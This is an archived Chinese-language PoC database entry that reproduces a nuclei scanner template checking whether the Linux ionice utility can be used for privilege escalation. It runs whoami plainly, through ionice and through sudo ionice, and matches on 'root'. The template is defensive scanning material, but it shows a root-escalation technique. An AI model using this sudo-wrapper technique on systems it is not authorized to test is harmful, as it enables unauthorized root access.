---
title: 'privesc-ionice: ionice - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ionice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ionice.yaml
biupoc_url: https://poc.biu.life/ti/CGQPJU_yW3Vrf7zCuuN4jY8mo_68A5Wpp_QU8aa3AkrJWkreAeffo4jetGEaQ2aV8FfC_kEyM7ky79WVyHk
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ionice.yaml
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-ionice: ionice - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CGQPJU_yW3Vrf7zCuuN4jY8mo_68A5Wpp_QU8aa3AkrJWkreAeffo4jetGEaQ2aV8FfC_kEyM7ky79WVyHk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ionice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ionice is a command-line utility in Linux that is used to set or get the I/O scheduling class and priority for a program. It allows users to control the I/O priority of a process, which can be useful for managing system resources and improving overall system performance.

## PoC

```yaml
id: privesc-ionice

info:
  name: ionice - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    ionice is a command-line utility in Linux that is used to set or get the I/O scheduling class and priority for a program. It allows users to control the I/O priority of a process, which can be useful for managing system resources and improving overall system performance.
  reference:
    - https://gtfobins.github.io/gtfobins/ionice/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,ionice,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      ionice whoami

  - engine:
      - sh
      - bash
    source: |
      sudo ionice whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100f63099618a33a6755740bd112d953eb59b420e929f0a29058df772aaca63cbb1022020ac0156520f2204525e680385f4b4109824df12aa37ea9060b9b72447b63662:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-ionice-ionice-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-ionice-ionice-privilege-escalation.yaml)


## 参考链接

- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ionice.yaml
- https://www.piwheels.org/logs/0000/1146/3624.txt
